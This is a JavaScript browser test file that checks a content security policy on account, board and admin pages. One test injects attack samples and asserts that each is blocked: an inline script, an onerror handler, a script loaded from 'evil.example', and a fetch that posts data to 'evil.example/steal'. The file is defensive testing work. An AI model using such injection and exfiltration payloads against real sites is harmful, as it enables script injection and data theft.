'use strict';
// Content security policy on the pages that hold a session or a league identity (5 Dec 2026,
// security review; tools/csp.js). The pages must run exactly as before under their own policy,
// and an injected script must neither run nor send anything out.
const {test,expect,H,goto}=require('./support');
const PAGES=['account.html','board.html','admin.html'];
const watch=phone=>phone.ctx.addInitScript(()=>{window.__csp=[];document.addEventListener('securitypolicyviolation',e=>window.__csp.push(e.effectiveDirective+' '+e.blockedURI));});

for(const page of PAGES)test('CSP-BROWSER-01: GIVEN '+page+' WHEN it loads and settles THEN its own scripts, styles, fonts and calls all pass the policy',async({phone})=>{
 await watch(phone);
 const cons=[];phone.p.on('console',m=>{if(/Content Security Policy|Content-Security-Policy/i.test(m.text()))cons.push(m.text());});
 await goto(phone,page);await H.wait(phone.p,3000);
 expect(await phone.p.evaluate(()=>window.__csp)).toEqual([]);
 expect(cons).toEqual([]);expect(phone.errors).toEqual([]);
 expect(await phone.p.evaluate(()=>document.querySelectorAll('script:not([src])').length)).toBeGreaterThan(0);
});

for(const page of PAGES)test('CSP-BROWSER-02: GIVEN '+page+' WHEN a script is injected into it THEN it does not run, cannot load from elsewhere and cannot send data out',async({phone})=>{
 await watch(phone);
 const out=[];phone.p.on('response',r=>{if(/evil\.example/.test(r.url()))out.push(r.url());});   // an answer means it left the page
 await goto(phone,page);
 const got=await phone.p.evaluate(async()=>{
  const inline=document.createElement('script');inline.textContent='window.__pwned=1';document.head.appendChild(inline);
  const div=document.createElement('div');div.innerHTML='<img src="x" onerror="window.__pwned2=1">';document.body.appendChild(div);
  const ext=document.createElement('script');ext.src='https://evil.example/x.js';document.head.appendChild(ext);
  let sent='sent';try{await fetch('https://evil.example/steal?d=1',{method:'POST',body:'x'});}catch(e){sent='blocked';}
  await new Promise(r=>setTimeout(r,200));
  return{pwned:window.__pwned,pwned2:window.__pwned2,sent,seen:window.__csp.map(v=>v.split(' ')[0])};
 });
 await H.wait(phone.p,500);
 expect(got.pwned).toBeUndefined();expect(got.pwned2).toBeUndefined();
 expect(got.sent).toBe('blocked');expect(out).toEqual([]);
 expect(got.seen).toEqual(expect.arrayContaining(['script-src-elem','script-src-attr','connect-src']));
});

test('CSP-BROWSER-03: GIVEN a signed-in admin WHEN every tab is opened THEN charts, figures and health checks all pass the policy',async({phone})=>{
 const F=require('./admin-fixtures');
 await watch(phone);await F.auth(phone);await F.publishing(phone);
 await phone.p.clock.setSystemTime(new Date('2026-11-27T17:40:00Z'));
 for(const tab of ['','#players','#puzzles','#lab','#other','#settings']){
  await goto(phone,'about.html');await goto(phone,'admin.html'+tab);await H.wait(phone.p,2500);   // a fresh load each time
  expect(await phone.p.evaluate(()=>window.__csp),tab||'#today').toEqual([]);
 }
 expect(await phone.p.evaluate(()=>window.__rpc.length)).toBeGreaterThan(0);
 expect(phone.errors).toEqual([]);
});
